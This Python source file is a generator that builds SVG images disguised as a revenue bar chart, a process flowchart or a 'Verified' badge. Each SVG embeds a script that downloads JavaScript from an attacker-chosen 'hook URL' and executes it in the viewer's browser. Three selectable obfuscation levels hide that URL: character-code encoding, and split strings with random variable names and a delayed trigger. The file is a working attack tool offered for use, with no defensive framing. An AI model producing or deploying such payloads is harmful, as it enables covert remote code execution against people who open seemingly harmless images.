import asyncio
import hashlib
import os
import random
import string


class SvgPayloadBuilder:

    def _rand_var(self):
        return "_0x" + "".join(random.choices(string.hexdigits[:16], k=4))

    def _load_snippet(self, url_expr: str) -> str:
        """XHR-based loader that works in both HTML and SVG document contexts."""
        return (
            f"var x=new XMLHttpRequest();"
            f"x.open('GET',{url_expr},true);"
            f"x.onload=function(){{new Function(x.responseText)()}};"
            f"x.send();"
        )

    def _generate_script(self, hook_url: str, obfuscation_level: int) -> str:
        if obfuscation_level == 0:
            return self._load_snippet(f'"{hook_url}"')

        if obfuscation_level == 1:
            chars = ",".join(str(ord(c)) for c in hook_url)
            return (
                f"var u=String.fromCharCode({chars});"
                + self._load_snippet("u")
            )

        v_url = self._rand_var()
        v_parts = self._rand_var()

        chunk_size = max(2, len(hook_url) // 5)
        parts = []
        for i in range(0, len(hook_url), chunk_size):
            parts.append(hook_url[i : i + chunk_size])
        parts_js = "[" + ",".join(f'"{p}"' for p in parts) + "]"

        return (
            f"var {v_parts}={parts_js};"
            f"var {v_url}={v_parts}.join('');"
            f"setTimeout(function(){{"
            + self._load_snippet(v_url)
            + f"}},50);"
        )

    def _template_chart(self) -> str:
        bars = ""
        labels = ""
        values = [65, 120, 90, 145, 80, 110]
        bar_labels = ["Jan", "Feb", "Mar", "Apr", "May", "Jun"]
        colors = ["#4285f4", "#34a853", "#fbbc05", "#ea4335", "#5f6368", "#1a73e8"]
        for i, (val, label, color) in enumerate(zip(values, bar_labels, colors)):
            x = 80 + i * 60
            bar_h = val
            y = 280 - bar_h
            bars += f'  <rect x="{x}" y="{y}" width="40" height="{bar_h}" fill="{color}" rx="2"/>\n'
            labels += f'  <text x="{x + 20}" y="300" text-anchor="middle" font-size="12" fill="#333">{label}</text>\n'

        return (
            '  <rect x="40" y="20" width="420" height="30" fill="#f8f9fa" rx="4"/>\n'
            '  <text x="250" y="42" text-anchor="middle" font-size="16" font-weight="bold" fill="#202124">Quarterly Revenue Report</text>\n'
            '  <line x1="60" y1="280" x2="440" y2="280" stroke="#dadce0" stroke-width="1"/>\n'
            '  <line x1="60" y1="60" x2="60" y2="280" stroke="#dadce0" stroke-width="1"/>\n'
            + bars
            + labels
            + '  <line x1="60" y1="160" x2="440" y2="160" stroke="#dadce0" stroke-width="0.5" stroke-dasharray="4"/>\n'
            + '  <line x1="60" y1="220" x2="440" y2="220" stroke="#dadce0" stroke-width="0.5" stroke-dasharray="4"/>\n'
            + '  <line x1="60" y1="100" x2="440" y2="100" stroke="#dadce0" stroke-width="0.5" stroke-dasharray="4"/>\n'
            + '  <text x="50" y="164" text-anchor="end" font-size="10" fill="#5f6368">$50k</text>\n'
            + '  <text x="50" y="104" text-anchor="end" font-size="10" fill="#5f6368">$100k</text>\n'
            + '  <text x="50" y="284" text-anchor="end" font-size="10" fill="#5f6368">$0</text>\n'
        )

    def _template_diagram(self) -> str:
        return (
            '  <rect x="160" y="20" width="140" height="40" rx="6" fill="#4285f4" stroke="#3367d6" stroke-width="1.5"/>\n'
            '  <text x="230" y="45" text-anchor="middle" font-size="13" fill="#fff">Start Process</text>\n'
            '  <line x1="230" y1="60" x2="230" y2="90" stroke="#5f6368" stroke-width="1.5" marker-end="url(#arrow)"/>\n'
            '  <rect x="140" y="90" width="180" height="40" rx="6" fill="#fff" stroke="#dadce0" stroke-width="1.5"/>\n'
            '  <text x="230" y="115" text-anchor="middle" font-size="12" fill="#202124">Validate Input</text>\n'
            '  <line x1="230" y1="130" x2="230" y2="160" stroke="#5f6368" stroke-width="1.5" marker-end="url(#arrow)"/>\n'
            '  <polygon points="230,160 280,195 230,230 180,195" fill="#fbbc05" stroke="#f9a825" stroke-width="1.5"/>\n'
            '  <text x="230" y="199" text-anchor="middle" font-size="11" fill="#202124">Valid?</text>\n'
            '  <line x1="280" y1="195" x2="370" y2="195" stroke="#5f6368" stroke-width="1.5" marker-end="url(#arrow)"/>\n'
            '  <text x="325" y="188" text-anchor="middle" font-size="10" fill="#ea4335">No</text>\n'
            '  <rect x="370" y="175" width="100" height="40" rx="6" fill="#fce8e6" stroke="#ea4335" stroke-width="1.5"/>\n'
            '  <text x="420" y="200" text-anchor="middle" font-size="11" fill="#c5221f">Error</text>\n'
            '  <line x1="230" y1="230" x2="230" y2="260" stroke="#5f6368" stroke-width="1.5" marker-end="url(#arrow)"/>\n'
            '  <text x="240" y="248" font-size="10" fill="#34a853">Yes</text>\n'
            '  <rect x="140" y="260" width="180" height="40" rx="6" fill="#fff" stroke="#dadce0" stroke-width="1.5"/>\n'
            '  <text x="230" y="285" text-anchor="middle" font-size="12" fill="#202124">Process Data</text>\n'
            '  <line x1="230" y1="300" x2="230" y2="330" stroke="#5f6368" stroke-width="1.5" marker-end="url(#arrow)"/>\n'
            '  <rect x="160" y="330" width="140" height="40" rx="6" fill="#34a853" stroke="#1e8e3e" stroke-width="1.5"/>\n'
            '  <text x="230" y="355" text-anchor="middle" font-size="13" fill="#fff">Complete</text>\n'
            '  <defs>\n'
            '    <marker id="arrow" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">\n'
            '      <path d="M 0 0 L 10 5 L 0 10 z" fill="#5f6368"/>\n'
            '    </marker>\n'
            '  </defs>\n'
        )

    def _template_icon(self) -> str:
        return (
            '  <circle cx="200" cy="180" r="80" fill="#4285f4" opacity="0.9"/>\n'
            '  <circle cx="200" cy="180" r="60" fill="none" stroke="#fff" stroke-width="3"/>\n'
            '  <path d="M175,180 L190,195 L225,160" fill="none" stroke="#fff" stroke-width="6" stroke-linecap="round" stroke-linejoin="round"/>\n'
            '  <text x="200" y="290" text-anchor="middle" font-size="14" font-weight="bold" fill="#202124">Verified</text>\n'
        )

    def _build_svg(self, hook_url: str, template: str, obfuscation_level: int) -> str:
        templates = {
            "chart": self._template_chart,
            "diagram": self._template_diagram,
            "icon": self._template_icon,
        }

        content_fn = templates.get(template, self._template_chart)
        content = content_fn()
        script_body = self._generate_script(hook_url, obfuscation_level)

        width = 500
        height = 400 if template != "icon" else 320

        return (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            f'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" '
            f'width="{width}" height="{height}" viewBox="0 0 {width} {height}">\n'
            f'{content}'
            f'  <script type="text/javascript">\n'
            f'    {script_body}\n'
            f'  </script>\n'
            f'</svg>\n'
        )

    async def build(
        self,
        hook_url: str,
        output_dir: str,
        options: dict | None = None,
    ) -> dict:
        options = options or {}
        template = options.get("svg_template", "chart")
        obfuscation_level = options.get("obfuscation_level", 0)
        filename = options.get("filename", "image.svg")

        svg = self._build_svg(hook_url, template, obfuscation_level)

        os.makedirs(output_dir, exist_ok=True)
        output_path = os.path.join(output_dir, filename)
        with open(output_path, "w", encoding="utf-8") as f:
            f.write(svg)

        return {
            "output": output_path,
            "hook_url": hook_url,
            "template": template,
            "obfuscation_level": obfuscation_level,
            "size": len(svg),
            "hash": hashlib.sha256(svg.encode()).hexdigest()[:16],
        }


async def main():
    import sys

    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <hook_url> [output_dir] [template] [obfuscation_level]")
        sys.exit(1)

    hook_url = sys.argv[1]
    output_dir = sys.argv[2] if len(sys.argv) > 2 else "./svg_output"
    template = sys.argv[3] if len(sys.argv) > 3 else "chart"
    obf_level = int(sys.argv[4]) if len(sys.argv) > 4 else 0

    builder = SvgPayloadBuilder()
    result = await builder.build(
        hook_url, output_dir, {"svg_template": template, "obfuscation_level": obf_level}
    )
    print(f"[+] SVG payload generated: {result['output']}")
    print(f"    Template: {result['template']}")
    print(f"    Obfuscation: {result['obfuscation_level']}")
    print(f"    Size: {result['size']} bytes")
    print(f"    Hash: {result['hash']}")


if __name__ == "__main__":
    asyncio.run(main())
